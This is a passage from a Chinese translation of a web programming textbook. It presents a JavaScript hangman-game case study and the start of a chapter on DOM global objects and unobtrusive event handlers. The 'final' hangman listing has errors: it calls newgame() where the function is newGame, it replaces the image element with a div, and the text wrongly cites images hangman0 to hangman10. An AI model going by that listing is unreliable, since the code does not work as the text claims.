在示例 8.54 中，如果用户单击 OK 按钮，则假设的函数 closeAccount 执行。否则，不会进入 if 语句的语句块，函数不会被调用。

### 示例 8.54 确认框

```
if (confirm("Are you sure?")) {
    closeAccount();
}
```

![](img/b9238616310716971170a44e5b96fc70_338_0.png)

## 自我检查

- 18. 在以下代码的标记点处，变量 a、b、c、d 和 e 的值是什么？

```
var a = 1;
b = 2;
var c = 3;
function f() {
    a = 4;
    var c = 5;
    var d = 6;
    e = 6;
}
f(); // call the f function
// marked point, here
```

- 19. 编写代码构建一个包含 3 个元素的新数组：你的名、中间名和姓。

- 20. slice 和 splice 方法对数组做什么？它们有何不同？

- 21. 以下代码执行后数组中包含哪些元素？

```
var a = ["Stef", "Amit"];
a.push("Brian");
a.unshift("Morgan");
a.pop();
a.shift();
a.sort();
a.splice(1, 0, "Victoria");
```

- 22. 编写一个函数，接受一个字符串作为参数，如果该字符串是回文（正反读一样），则弹出一条消息。

- 23. 编写一个函数，接受一个华氏温度并将其转换为（返回）摄氏温度。

## 8.5 案例研究：猜单词游戏

在本节中，我们将构建一个由 JavaScript 驱动的网页来玩猜单词游戏。在这个游戏中，计算机随机选择一个单词，玩家通过猜测字母来尝试猜出单词。最初，玩家看到一系列代表单词字母的空格。每次玩家猜测一个确实出现在单词中的字母时，该字母的每个出现位置都会被揭示。如果玩家猜测一个不出现在单词中的字母，则屏幕上会画出一个绞刑人的身体部位。先画头，然后是身体、左臂、右臂、左腿和右腿。如果玩家猜错了六个字母，则会画出完整的绞刑人，玩家输掉游戏。如果玩家在不犯 6 次错误的情况下猜出单词的所有字母，则玩家赢得游戏。图 8.14 显示了我们页面在游戏中期的预期外观。

![](img/b9238616310716971170a44e5b96fc70_339_0.png)

### 图 8.14 猜单词页面预期外观

页面本身将使用 HTML/CSS 编写，但所有各种行为和用户交互都必须使用 JavaScript 完成。这个页面很复杂，不容易编码，因此我们应该遵循逐步过程来实现它。以下是我们解决这个问题的建议步骤：

- 1. 设置初始 HTML 和 CSS 代码。
- 2. 在 JavaScript 中实现新游戏行为，以便我们可以按下新游戏按钮，并在页面上看到一个充满空格 \_ 字符的单词出现。
- 3. 实现行为，以便用户可以猜测字母并在页面上显示猜测。
- 4. 确定给定字母是否在单词中找到；编写代码处理每种情况。
- 5. 为游戏添加润色，例如能够玩多局游戏、防止用户重复猜测同一个字母等等。

## 8.5.1 初始化 HTML/CSS 代码

页面主体中有几个主要元素。有一个绞刑人的图像，随着游戏进行会变化以显示不同的图像。我们有 7 个 GIF 图像，代表绞刑人的各种状态。图 8.15 显示了其中几张图像。初始空绞刑人是 hangman6.gif，意味着玩家还剩 6 次猜测。完全形成的“死亡”绞刑人是 hangman0.gif，意味着玩家还剩 0 次猜测。

![](img/b9238616310716971170a44e5b96fc70_340_0.png)

![](img/b9238616310716971170a44e5b96fc70_340_1.png)

![](img/b9238616310716971170a44e5b96fc70_340_2.png)

### 图 8.15 猜单词图像

页面上有一个区域显示隐藏单词的当前状态以及哪些字母可见；我们将此称为“提示”区域。由于我们需要 JavaScript 来显示正确的单词提示，目前我们只需在此处放置初始文本“Press New Game to play!”。我们需要一个文本框和一个按钮来输入和提交猜测。文本框的 size 和 maxlength 将为 1，因为用户只能输入单个字母。示例 8.55 显示了完整的初始 HTML 代码及其在浏览器中的外观。

```
<!DOCTYPE HTML>
<html>
<head>
<title>Hangman</title>
</head>
<body>
<div><img src="hangman6.gif" alt="hangman" /></div>
<div id="clue">Press New Game to play!</div>
<div>
<input type="text" size="1" maxlength="1" />
<button>Guess</button>
</div>
<div id="newgamearea"><button>New Game</button></div>
</body>
</html>
```

![](img/b9238616310716971170a44e5b96fc70_340_3.png)

### 示例 8.55 猜单词初始 HTML 代码

我们还将添加一些 CSS 来让页面看起来不那么单调。我们将页面内容居中，并为单词提示设置较大的 Courier 字体和一些内边距。示例 8.56 显示了完整的 CSS 代码和更新后的页面外观。

```
<link href="hangman.css" type="text/css" rel="stylesheet" />
```

```
body {
 text-align: center;
}
#clue {
 font-family: monospace;
 font-size: 2em;
 padding: 1em;
}
#newgamearea {
 margin-top: 2em;
}
```

![](img/b9238616310716971170a44e5b96fc70_341_0.png)

### 示例 8.56 猜单词初始 CSS 代码

到目前为止，页面毫无生气，玩家无法玩游戏。我们将在下一部分实现。

## 8.5.2 使用 JavaScript 选择单词

现在让我们编写一些初始代码来随机选择一个单词并在页面上显示该单词。我们将使用 JavaScript 来完成此操作。首先，我们将在 HTML 页面的头部添加一行，将页面链接到 JavaScript 文件：

```
<script src="hangman.js" type="text/javascript"></script>
```

当用户单击新游戏按钮时应选择随机单词；让我们决定此代码将位于名为 newgame 的函数中。我们在新游戏按钮上指定一个 onclick 处理程序来调用此（尚未编写）函数。





<button onclick="newGame();">新游戏</button>

newGame 函数应该做什么？首先，我们需要一个可供选择的单词列表。你可以编造任何想要的单词列表，但我们将把几个单词放入一个数组中，并将此数组声明为全局变量。你随时可以稍后扩展此列表，以便进行更具挑战性的游戏。

```
// list of random words to choose from
var POSSIBLE_WORDS = ["obdurate", "verisimilitude", "defenestrate",
"obsequious", "dissonant", "toady", "idempotent"];
```

我们的 newGame 函数必须从此数组中选择一个随机元素。回顾一下，你可以使用 Math.random 选择 0 到 1 之间的随机实数。我们可以通过将其乘以数组的长度，然后使用 parseInt 将其截断为整数，来选择一个随机数组索引。

```
// choose a random word
var randomIndex = parseInt(Math.random() * POSSIBLE_WORDS.length);
var word = POSSIBLE_WORDS[randomIndex];
```

现在我们已经选好了单词，必须在页面上向用户显示提示。由于用户最初没有猜中任何字母，单词的所有字母都应该显示为下划线，字母之间用空格分隔。例如，如果单词是 "toady"，提示字符串应该是 "_ _ _ _ _ "。我们可以使用 for 循环生成这样的提示字符串，然后使用 document.getElementById 获取表示 id 为 clue 的 div 的 DOM 对象，将其注入到页面中。示例 8.57 展示了目前为止 newGame 函数的完整代码以及点击 New Game 按钮后网页的外观。

```
// Chooses a new random word and displays its clue on the page.
function newGame() {
  // choose a random word
  var randomIndex = parseInt(Math.random() * POSSIBLE_WORDS.length);
  var word = POSSIBLE_WORDS[randomIndex];

  // show initial word clue - all underscores
  var clueString = "";
  for (var i = 0; i < word.length; i++) {
    clueString += "_ ";
  }

  var clue = document.getElementById("clue");
  clue.innerHTML = clueString;
}
```

![](img/b9238616310716971170a44e5b96fc70_343_0.png)

示例 8.57 新游戏 JavaScript 代码

## 8.5.3 猜测字母

现在让我们编写代码，以便玩家可以猜测隐藏单词中的字母。用户将在文本框中输入一个猜测字母并单击 Guess 按钮，因此我们需要监听该按钮上的点击事件。我们的事件处理函数需要从文本框中获取字母，然后搜索 word 变量字符串中的字母，看是否有任何字母与其匹配。如果有，它应该在屏幕上显示它们，替换掉原来的下划线。为此，我们将为 Guess 按钮设置 onclick 属性，并为文本框设置 id 属性，以便我们的代码可以获取其值。我们还需要页面上的一个位置来显示用户的猜测，因此让我们向 HTML 添加一个 div：

```
<div>
  <input id="guess" type="text" size="1" maxlength="1" />
  <button onclick="guessLetter();">Guess</button>
</div>
...
<div id="guesses"></div>
```

在我们的 JavaScript 代码中，我们将需要在多个函数中访问 word 变量。无论是选择随机单词的 newGame 函数，还是 guessLetter 函数，都需要访问它。因此，我们将 word 改为全局变量。我们还需要另一个全局变量来跟踪用户猜过的所有字母。让我们将它们存储为一个名为 guesses 的字符串，初始为空，随着字母的添加而增长：

```
// global variables
var word = ""; // the random word the user is trying to guess
var guesses = ""; // letters the player has guessed
```

```
// Chooses a new random word and displays its clue on the page.
function newGame() {
 // choose a random word
 var randomIndex = parseInt(Math.random() * POSSIBLE_WORDS.length);
 word = POSSIBLE_WORDS[randomIndex];
 ...
```

我们的 guessLetter 方法将从文本框中获取要猜的字母，并将其添加到全局 guesses 字符串中。然后我们需要更新单词的显示，以便任何相关的下划线都变为可见字母。newGame 函数目前有一个循环，用于创建下划线字符串来更新页面上提示区域的文本。由于我们将在不同位置更新页面外观，因此让我们为其创建一个名为 updatePage 的辅助函数，该函数检查我们所做的猜测，使用它们来构建一个字符串，并显示它。在这个字符串中，已猜中的提示字母是可见的，而未猜中的字母则显示为下划线。我们还将让 updatePage 函数显示玩家当前做出的所有猜测：

```
// Updates the word clue to display the current game state.
function updatePage() {
 var clueString = "";
 for (var i = 0; i < word.length; i++) {
 var letter = word.charAt(i);
 if (guesses.indexOf(letter) != -1) { // letter has been guessed
 clueString += letter + " ";
 } else { // not guessed
 clueString += "_ ";
 }
 }
 var clue = document.getElementById("clue");
 clue.innerHTML = clueString;
 // show guesses made by player
 var guessesArea = document.getElementById("guesses");
 guessesArea.innerHTML = "Guesses: " + guesses;
}
```

添加此内容后，newGame 函数被缩短为以下代码：

```
// Chooses a new random word and displays its clue on the page.
function newGame() {
 // choose a random word
 var randomIndex = parseInt(Math.random() * POSSIBLE_WORDS.length);
 word = POSSIBLE_WORDS[randomIndex];
 updatePage(); // show initial word clue - all underscores
}
```

我们的 guessLetter 函数将获取用户输入的字母并将其添加到猜测列表中。然后它将调用 updatePage 来在猜测区域显示所有猜测：

```
// Guesses a letter. Called when the user presses the Guess button.
function guessLetter() {
 var input = document.getElementById("guess");
 var letter = input.value;
 guesses += letter;
 updatePage(); // rebuild word clue
}
```

![](img/b9238616310716971170a44e5b96fc70_345_0.png)

图 8.16 猜词游戏页面外观，阶段 3（进行几次猜测后）

## 8.5.4 正确和错误的猜测

我们仍然没有解决猜词游戏中最令人难忘的部分：随着用户做出错误猜测，绞刑架上的人形会逐渐增加更多身体部位的图像。我们需要编写代码来区分哪些猜测是正确的，哪些是错误的，并使用此来更新绞刑架图像以及检测游戏何时结束。

在我们的游戏中，我们将在游戏结束前给玩家 6 次猜测机会。让我们将其表示为一个全局常量，并声明一个表示玩家还剩下多少次猜测的全局变量：

```
var MAX_GUESSES = 6; // number of total guesses per game
var guessCount = MAX_GUESSES; // number of guesses player has left
```

当开始新游戏时，我们应该将猜测次数重置为最大值并清空我们的猜测：

```
function newGame() {
 var randomIndex = parseInt(Math.random() * POSSIBLE_WORDS.length);
 word = POSSIBLE_WORDS[randomIndex];
 guessCount = MAX_GUESSES;
 guesses = "";
 ...
```

现在我们需要修改 guessLetter 函数，以检查猜测是正确还是错误。我们可以使用其 indexOf 方法来检查猜测是否出现在随机单词中。

```
// Guesses a letter. Called when the user presses the Guess button.
function guessLetter() {
  var input = document.getElementById("guess");
  var letter = input.value;
  if (word.indexOf(letter) < 0) {
    guessCount--; // an incorrect guess
  }
  guesses += letter;
  updatePage();
}
```

现在我们正在统计用户还剩下多少次猜测，在更新页面外观时，我们可以更新绞刑架图像以反映这一点。要通过 DOM 在 JavaScript 中操作图像，我们必须在 HTML 代码中为其赋予 id 属性：

```
<div><img id="hangmanpic" src="hangman6.gif" alt="hangman" /></div>
```

回顾一下，我们有 hangman.gif 到 hangman10.gif 的图片，每张图片都表示当用户剩余特定次数猜测时应显示的图片。因此，我们需要根据剩余猜测次数将图像的 src 属性设置为相应的图片：

```
// Updates the hangman image, word clue, etc. to the current game state.
function updatePage() {
  // update hangman image
  var image = document.getElementById("hangmanpic");
  image.src = "hangman" + guessCount + ".gif";
}
```

我们还应该让游戏在玩家赢或输时告知玩家。我们可以通过检查我们的全局变量来判断这一点。如果用户没有剩余猜测次数，则游戏失败。否则，如果页面上的提示字符串中仍然有一些下划线，则游戏仍在进行中。否则，用户已赢得游戏。因此，我们可以将以下代码添加到 updatePage 函数的末尾：

```
// show the guesses the player has made
var guessesArea = document.getElementById("guesses");
if (guessCount == 0) {
  guessesArea.innerHTML = "You lose."; // game over (loss)
} else if (clueString.indexOf("_") < 0) {
  guessesArea.innerHTML = "You win!!!"; // game over (win)
} else {
  guessesArea.innerHTML = "Guesses: " + guesses;
}
```

图 8.17 显示了页面在两种不同状态下的外观：一种是用户输掉游戏的状态，另一种是游戏获胜的状态。





![](img/b9238616310716971170a44e5b96fc70_347_0.png)

## 图 8.17 猜单词游戏页面外观，第 4 阶段

我们的游戏此时有一个严重的 bug：它允许用户在游戏结束后继续猜测。如果游戏失败（剩余 0 次猜测）或获胜（页面提示字符串中不再有下划线），我们就不应该让用户再进行猜测。顺便提一下，我们还应该防止用户重复猜测同一个字母。对 guessLetter 的以下修改可以实现这一点：

```
function guessLetter() {
    var input = document.getElementById("guess");
    var clue = document.getElementById("clue");
    var letter = input.value;
    if (guessCount == 0 || clue.innerHTML.indexOf("_") < 0 ||
        guesses.indexOf(letter) >= 0) {
        return; // game over, or already guessed this letter
    }
    ...
}
```

此时我们的游戏已经完成！当然，游戏可以改进和扩展，例如保存分数记录或设置 26 个按钮，每个按钮对应一个字母，这样用户就可以不用键盘进行游戏。但我们将此类改进作为练习留给读者。

### 8.5.5 最终文件内容

在前面各节的所有更改之后，hangman.html、hangman.css 和 hangman.js 的完整代码分别显示在示例 8.58、示例 8.59 和示例 8.60 中。

## 示例 8.58 hangman.html 的最终内容

```
<!DOCTYPE html>
<html>
<!-- Hangman game HTML code -->
<head>
    <title>Hangman</title>
    <link href="hangman.css" type="text/css" rel="stylesheet" />
    <script src="hangman.js" type="text/javascript"></script>
</head>
<body>
    <div id="hangmanpic" src="hangman6.gif" alt="hangman" ></div>
    <div id="clue">Press New Game to play</div>
    <div>
    <input id="guess" type="text" size="1" maxlength="1" />
    <button onclick="guessLetter();">Guess</button>
    </div>
    <div id="newgamearea">
    <button onclick="newgame();">New Game</button>
    </div>
    <div id="guesses"></div>
</body>
</html>
```

## 示例 8.59 hangman.css 的最终内容

```
/* Hangman game CSS code */
body {
    text-align: center;
}

/* bottom area containing the New Game button */
#newgamearea {
    margin-top: 2em;
}

/* large courier font for word clues and guesses */
#clue, #guesses {
    font-family: monospace;
    font-size: 2em;
    padding: 1em;
}
```

## 示例 8.60 hangman.js 的最终内容

```
// Hangman game JavaScript code
// This file defines the event behavior for the Hangman game.

// constants
var MAX_GUESSES = 6;    // number of total guesses per game
var POSSIBLE_WORDS = ["obdurate", "verisimilitude", "defenestrate",
    "obsequious", "dissonant", "toady", "idempotent"];

// global variables
var word = "";        // random word user is trying to guess
var guesses = "";     // letters the player has guessed
var guessCount = MAX_GUESSES; // number of guesses player has left

// Chooses a new random word and displays its clue on the page.
function newGame() {
    // choose a random word
    var randomIndex = parseInt(Math.random() * POSSIBLE_WORDS.length);
    word = POSSIBLE_WORDS[randomIndex];
    guessCount = MAX_GUESSES;
    guesses = "";     // show initial word clue - all underscores
    updatePage();
}

// Guesses a letter. Called when the user presses the Guess button.
function guessLetter() {
    var input = document.getElementById("guess");
    var clue = document.getElementById("clue");
    var letter = input.value;

    if (guessCount == 0 || clue.innerHTML.indexOf("_") < 0 ||
        guesses.indexOf(letter) >= 0) {
        return;   // game is over, or already guessed this letter
    }

    guesses += letter;  // game is over, or already guessed this letter

    if (word.indexOf(letter) < 0) {
        guessCount--;   // an incorrect guess
    }

    updatePage();   // update word clue, image, etc.
}

// Updates the hangman image, word clue, etc. to the current game state.
function updatePage() {
    // update clue string such as "h _ l l _"
    var clueString = "";
    for (var i = 0; i < word.length; i++) {
        var letter = word.charAt(i);
        if (guesses.indexOf(letter) >= 0) {   // letter has been guessed
            clueString += letter + " ";
        } else {                    // not guessed
            clueString += "_ ";
        }
    }

    var clue = document.getElementById("clue");
    clue.innerHTML = clueString;

    var guessArea = document.getElementById("guesses"); // show guesses
    if (guessCount == 0) {
        guessArea.innerHTML = "You lose."; // game over (loss)
    } else if (clueString.indexOf("_") < 0) {
        guessArea.innerHTML = "You win!!!"; // game over (win)
    } else {
        guessArea.innerHTML = "Guesses: " + guesses;
    }
    var image = document.getElementById("hangmanpic"); // update hangman image
    image.src = "hangman" + guessCount + ".gif";
}
```

## 章节总结

- JavaScript 是一种轻量级脚本编程语言，最常用于使网页具有交互性。许多语法和规则比 Java 或 C 更为宽松。
- 在用户界面中，执行流程由用户与控件的交互决定。这些操作称为事件，此类程序称为事件驱动程序。
- 文档对象模型（DOM）是一组 JavaScript 对象，您的代码可以与之交互以操作当前网页的内容。
- 每个 HTML 元素的 DOM 对象可用于获取有关元素的信息，例如获取其文本或查找它是否被选中，或动态更改元素的样式。您可以使用 document.getElementById 函数访问 DOM 对象。
- JavaScript 有五种原始类型：Number、String、Boolean、null 和 undefined。Java 中常见的数字、字符串和布尔值的算术和逻辑运算符在 JavaScript 中也存在。注释语法也相同。
- 在 JavaScript 中，任何值都可以作为布尔测试。值 0、空字符串 ""、null 和 undefined 被视为 false，所有其他值都被视为 true。
- JavaScript 中的数组与 Java 类似，只不过它们会根据需要动态增长大小。

## 参考资料

- ECMAScript 规范: http://www.ecma-international.org/publications/standards/ecma-262.htm
- Mozilla 开发者中心 – Core JavaScript 1.5 指南: http://developer.mozilla.org/en/docs/Core_JavaScript_1.5_Guide
- Mozilla 开发者中心 – Core JavaScript 1.5 参考: http://developer.mozilla.org/en/docs/Core_JavaScript_1.5_Reference
- Microsoft 开发者网络 – JScript 语言参考: http://msdn2.microsoft.com/en-us/library/yek4yb4z(VS.85).aspx
- W3 Schools 样式 DOM 对象属性: http://www.w3schools.com/HTMLDOM/dom_obj_style.asp
- JavaScript: The Definitive Guide: http://books.google.com/books?id=VOS6lCsuT4C
- ppk on JavaScript by Quirksmode: http://www.quirksmode.org/js/contents.html
- JSLint 语法检查器: http://www.jslint.com/
- ECMAScript 5 严格模式: http://ejohn.org/blog/ecmascript-5-strict-mode-json-and-more/

# 第 9 章 文档对象模型（DOM）

![](img/b9238616310716971170a44e5b96fc70_352_0.png)

## 简介

在上一章中，我们了解了用于在网页中生成交互式客户端用户界面的 JavaScript 简介。Web 浏览器提供给 JavaScript 的一个关键功能是其文档对象模型（DOM），它将页面内容表示为用户可以检查和操作的 JavaScript 对象，以便对页面进行更改。

在本章中，我们将深入了解 DOM 的工作原理。我们将能够操作页面上的元素，从页面添加和删除元素，更改屏幕上的文本、样式、图片等。我们还将看到 DOM 作为连接对象的树的结构，并学习如何遍历和更改树的内容，以便动态地从页面添加和删除内容。

## 章节大纲

- 9.1 全局 DOM 对象
  - 9.1.1 不显眼的 JavaScript
  - 9.1.2 匿名函数
  - 9.1.3 关键字 this
- 9.2 DOM 元素对象
  - 9.2.1 与文本交互
  - 9.2.2 调整样式
  - 9.2.3 不显眼的样式
- 9.3 DOM 树
  - 9.3.1 DOM 节点
  - 9.3.2 遍历属性/方法
  - 9.3.3 遍历元素
  - 9.3.4 选择元素组
  - 9.3.5 创建和删除节点
- 9.4 案例研究：彩色方块
  - 9.4.1 初始 HTML/CSS 内容
  - 9.4.2 创建方块
  - 9.4.3 添加方块，更改颜色
  - 9.4.4 可点击方块
  - 9.4.5 最终文件内容

## 9.1 全局 DOM 对象

Web 浏览器提供六个重要的全局对象，您可以在 JavaScript 代码中访问这些对象。这些对象允许您的代码了解当前文档、浏览器窗口、URL 等。这六个对象显示在表 9.1 中。

| 对象名称 | 表示 |
|---|---|
| document | 当前网页 |
| history | 用户之前访问过的页面列表 |
| location | 当前网页的 URL |
| navigator | 您正在使用的 Web 浏览器 |
| screen | 浏览器和页面占据的屏幕区域 |
| window | 浏览器窗口 |

目前，我们最感兴趣的是 window 对象。这个对象代表整个浏览器窗口，是 DOM 层次结构中的顶级对象。window 对象有几个有用的方法，如表 9.2 所示。此外，我们迄今看到的全局函数（例如 alert）实际上是 window 对象的方法。即使是其他全局对象，例如 document 和 navigator，也是



实际上是 window 对象内部的属性，你可以选择使用它们的全名来引用，例如 window.location 或 window.history。你在 JavaScript 程序中编写的所有代码和变量都会成为 window 对象的一部分。

| Method Name(s) | Description |
|---|---|
| alert, confirm, prompt | 弹出框（参见 JavaScript 章节） |
| setInterval, setTimeout, clearInterval, clearTimeout | 计时器（参见 Events 章节） |
| open(URL, name, options) close() | 弹出新的浏览器窗口 |
| print() | 将网页发送到打印机 |
| blur(), focus() | 将窗口带到前台或后台 |
| moveBy(dx, dy) moveTo(x, y) | 将浏览器窗口移动到屏幕上的 (x, y) 位置 |
| resizeBy(dw, dh) resizeTo(width, height) | 调整浏览器窗口大小 |
| scrollBy(dx, dy) scrollTo(x, y) | 将页面滚动到特定位置 |

表 9.2 窗口对象的方法

document 对象表示当前网页，是当前网页上所有 HTML 元素的顶级对象。我们已经通过调用其 getElementById 方法与 document 对象进行了交互，以访问网页上的对象。表 9.3 列出了该对象的一些有用属性。document 对象还包含一些类数组属性，例如 forms[] 和 images[]，以及一些方法，例如 open()、close() 和 writeln()，但通常认为使用这些特性是不良风格，因此此处未列出。

| Property Name | Type | Description |
|---|---|---|
| body | DOM element | 页面 body 的 DOM 对象 |
| cookie | string | 提供给此页面的所有“cookie”（客户端数据）的字符串表示 |
| referrer | string | 用户在查看此文档之前查看的文档的 URL |
| title | string | 标题栏中显示的网页标题 |
| URL | string | 此网页的完整 URL |

表 9.3 document 对象的属性

document 对象中的属性非常有用。例如，document.body 属性可直接访问页面 <body> 标签的 DOM 对象，可用于为整个页面主体设置样式，或直接从页面主体添加/删除内容。本章稍后我们将了解更多关于访问页面上 DOM 元素的 document 方法和属性。

navigator 对象表示用户的浏览器。表 9.4 列出了其最有用的属性。

| Property Name | Type | Description |
|---|---|---|
| appName | string | 浏览器名称 |
| appVersion | string | 浏览器版本号 |
| cookieEnabled | boolean | 如果浏览器支持 cookie 则为 true |
| language | string | 用户的语言，例如 "en-US" |
| platform | string | 用户的操作系统，例如 "Win32" |
| userAgent | string | 表示用户浏览器、操作系统和版本的冗长“用户代理”字符串 |

表 9.4 navigator 对象的属性

navigator 对象最常见的用途是通过检查 navigator.appName 属性来了解用户使用的是哪种浏览器，在 IE 中其值可能为“Microsoft Internet Explorer”，在 Firefox 中可能为“Netscape”。但这是对该对象的不良用法，一方面是因为浏览器的功能始终在变化，另一方面是因为用户可以将浏览器设置为“伪造”其应用名称，使其成为任何他们想要的字符串。与其检查特定的浏览器，不如测试特定的 JavaScript 对象和功能。

history 对象表示用户在浏览器中访问过的先前页面列表。通过调用其方法，可以强制浏览器前进或后退到不同的页面。（这通常用于在网页上实现“后退”按钮。）表 9.5 列出了方法和属性。

| Method/Property Name | Description |
|---|---|
| back(), forward() | 将浏览器重定向到其上一页或下一页 |
| go(index) | 将浏览器重定向到历史记录中的特定页面 |
| length | 历史记录中的 URL 数量（属性） |

表 9.5 history 对象的方法和属性

screen 对象表示浏览器窗口和用户屏幕的整体。其属性可以告诉你屏幕的尺寸以及用户在系统上可用的颜色数量。表 9.6 总结了有用的属性。

| Property Name(s) | Type | Description |
|---|---|---|
| availHeight, availWidth | integer | 显示屏的宽度/高度，不包括任务栏 |
| colorDepth | integer | 用户显示器上可用的颜色位数 |
| height, width | integer | 显示屏的宽度/高度 |

表 9.6 screen 对象的属性

location 对象表示当前网页的 URL。表 9.7 列出了该对象的有用属性，以及如果当前页面的 URL 为以下内容时它们的值：

http://www.example.com:8080/foo/bar/index.html?a=b&c=d#link05

| Name | Type | Description | Example |
|---|---|---|---|
| hash | string | 锚点（URL 中 # 之后的部分） | "#link05" |
| host | string | 主机名和端口号 | "www.example.com:8080" |
| hostname | string | 主机/域名 | "www.example.com" |
| href | string | 完整 URL | (上述完整 URL) |
| pathname | string | 目录/文件名 | "/foo/bar/index.html" |
| port | string | 端口号（未指定时为空字符串） | "8080" |
| protocol | string | 协议，后跟冒号 | "http:" |
| search | string | 查询字符串（URL 中 ? 之后的部分） | "?a=b&c=d" |

表 9.7 location 对象的属性

示例 9.1 展示了几个全局 DOM 对象的用法。在截图中，我们按下了“Browser Info”按钮，显示我们正在使用 Windows 机器上的 Netscape（Firefox）浏览器。在我们的情况中，如果在本页面之前刚刚浏览过 kayak.com（一个旅游搜索网站），然后单击了“Go Back”按钮，我们将返回该网站。

```
<div>
<button onclick="getInfo();">Browser Info</button>
<button onclick="goBack();">Go Back</button><br /><br />
<span id="output"></span>
</div>

function getInfo() {
var span = document.getElementById("output");
span.innerHTML = "Browser: " + navigator.appName +
"; System: " + navigator.platform;
}

function goBack() {
history.back();
}
```

![](img/b9238616310716971170a44e5b96fc70_356_0.png)

浏览器: Netscape, 系统: Win32

示例 9.1 使用全局 DOM 对象

## 9.1.1 window.onload 和非侵入式 JavaScript

本教材之前看到的 JavaScript 事件代码在技术上属于不良风格。我们称之为 obtrusive JavaScript（侵入式 JavaScript），因为事件处理程序是附加在 HTML 中的。这会用大量 JavaScript 杂乱我们的 HTML 代码，并模糊内容与行为之间的区别。

非侵入式 JavaScript 一组用于编写风格良好的 JavaScript 代码的最佳实践，这些代码与网页内容保持分离。

在本节中，我们将了解如何编写非侵入式 JavaScript 代码。非侵入式 JavaScript 描述了一种在不将任何 JavaScript 放入 HTML 页面 body 中的情况下附加事件处理程序的方法。这将使我们的 HTML 代码更加整洁，并清晰地分离内容、呈现和行为。

非侵入式 JavaScript 代码。回想一下，在上一章中，我们编写了一个名为“Amazing Multiplier”的 JavaScript 驱动网页。在那个示例以及迄今为止的其他示例中，我们通过在 HTML 代码中放置事件属性来附加事件处理程序，如示例 9.2 中所示的代码。

全局 window 对象提供了可帮助我们编写非侵入式 JavaScript 代码的功能。

事实证明，像这样在 HTML 代码中附加事件处理程序是不良风格，是本章需要改掉的习惯。

```
<!DOCTYPE html>
<html>
<head>
<script src="multiply.js" type="text/javascript"></script>
</head>
<body>
<h1>The Amazing Multiplier</h1>
<div>
<input id="num1" type="text" size="3" /> *
<input id="num2" type="text" size="3" /> =
<span id="answer"></span><br />
<button onclick="compute();">Compute!</button>
</div>
</body>
</html>
```

## 示例 9.2 在 HTML 代码中附加事件处理程序（不良风格）

```
// Multiplies two numbers typed into input boxes on the page,
// and displays the result in a span on the page.
function compute() {
var input1 = document.getElementById("num1"); // fetch the 2 numbers
var input2 = document.getElementById("num2");
var answer = document.getElementById("answer");
var result = input1.value * input2.value; // compute result
answer.innerHTML = result;
}
```

## 示例 9.3 乘法器原始 JavaScript 代码

在 HTML 代码中附加 onclick="compute();" 事件处理程序之所以是不良风格，是因为它在内容和代码之间提供了糟糕的分离。回想本教材早期提到的，理想的网站将页面分为三部分：内容（HTML 文件）、呈现/样式信息（CSS 文件）和代码/脚本（JS 文件）。我们的页面不必要地将 HTML 内容和 JavaScript 事件行为混合在一起。这是不良的编程风格，很像将视觉样式直接放入 HTML 而不是将它们分离到各自的 CSS 文件中一样。

我们可以通过在 JavaScript 代码中附加和删除事件处理程序来将 HTML 与脚本代码分开。如果利用这一能力，我们将能够从 HTML 代码中删除所有 onclick... 属性。在 JavaScript 代码中附加事件处理程序的关键是利用 DOM 对象的事件属性。





DOM 对象具有与 HTML 事件属性匹配的属性，例如 onclick 和 onchange。附加此类事件的语法如示例 9.4 所示。

```
element.event = functionName;
```

## 示例 9.4 通过 DOM 附加事件处理程序的语法模板

例如，如果您的页面有一个 id 为 "ok" 的按钮，并且您想在此按钮上设置一个调用 booyah 函数的事件处理程序，以前您会这样写：

```
<button id="ok" onclick="booyah()">Okay</button>
```

但在我们的新非侵入式风格中，您将改为在 JavaScript 代码中附加处理程序，如示例 9.5 所示：

```
<button id="ok">Okay</button>
```

```
// attach onclick handler to Okay button
var okayButton = document.getElementById("ok");
okayButton.onclick = booyah;
```

## 示例 9.5 非侵入式附加的事件处理程序

请注意，函数名后不加括号，因为该行代码只是赋值函数，而不是调用它。就这样！如果我们对所有事件处理程序都这样做，现在可以从 HTML 中删除所有 JavaScript 代码，除了页面标题中用于首次加载 JS 文件的初始 script 标签。

接下来自然要问的问题是，应该将附加事件处理程序的代码放在哪里？如果将附加处理程序的代码放在 .js 文件的全局代码中，它将无法正常工作。您会收到诸如 "okayButton has no properties" 之类的错误。这是因为浏览器在加载 script 标签时运行您的全局代码，也就是读取页面标题的时候。此时，浏览器尚未读取页面的 body，也尚未创建表示其元素的 DOM 对象。因此，您还不能向元素附加事件处理程序。

我们想要的是一种方法，在浏览器读取并创建完页面 body 后立即运行一些代码。window 对象可以帮助我们实现这一点。它公开了几个与页面整体相关的自身事件。表 9.8 列出了一些最有用的事件。

| 事件名称 | 描述 |
|---|---|
| onerror | 加载文档或图像时发生错误 |
| onload | 浏览器加载页面 |
| onresize | 浏览器窗口大小调整 |
| onunload | 浏览器退出页面 |

## 表 9.8 window 对象的事件

window.onload 事件在浏览器完成页面加载时发生。这正是我们想要附加处理程序的时候。示例 9.6 显示了此代码的模板。

```
window.onload = functionName;
...
function functionName() {
code to attach event handlers;
}
```

## 示例 9.6 window.onload 处理程序的语法模板

示例 9.7 演示了非侵入式 JavaScript 技术。请注意，我们已成功从 HTML 代码中删除 onclick 代码，使其更清晰、更易读。

```
...
<button id="compute">Compute!</button>
...
```

```
window.onload = pageload;

// called when page loads; sets up event handlers
function pageload() {
    var computeButton = document.getElementById("compute");
    computeButton.onclick = compute;
}
```

```
// Multiplies two numbers typed into input boxes on the page,
// and displays the result in a span on the page.
function compute() {
    var input1 = document.getElementById("num1"); // fetch the 2 numbers
    var input2 = document.getElementById("num2");
    var answer = document.getElementById("answer");
    var result = input1.value * input2.value; // compute result
    answer.innerHTML = result;
}
```

## 示例 9.7 非侵入式乘法器代码

生成的 HTML 代码更清晰，但 JavaScript 稍逊一筹。了解每段代码确切的执行时机非常重要。当浏览器加载页面的 HTML 文件并到达 head 部分的 script 标签时，它会声明（但不运行）pageload 和 compute 函数，并将 pageload 附加为页面加载完成时的事件处理程序。浏览器继续加载页面的其余部分。当它加载完 HTML 文件的末尾（</html> 标签）时，会触发 window.onload 事件，导致 pageload 函数执行。这会将 compute 函数作为 onclick 事件处理程序附加到 Compute 按钮上，因此如果用户稍后单击该按钮，该函数将执行。好了！

## 常见错误

事件处理程序中的括号和大小写

![](img/b9238616310716971170a44e5b96fc70_359_0.png)

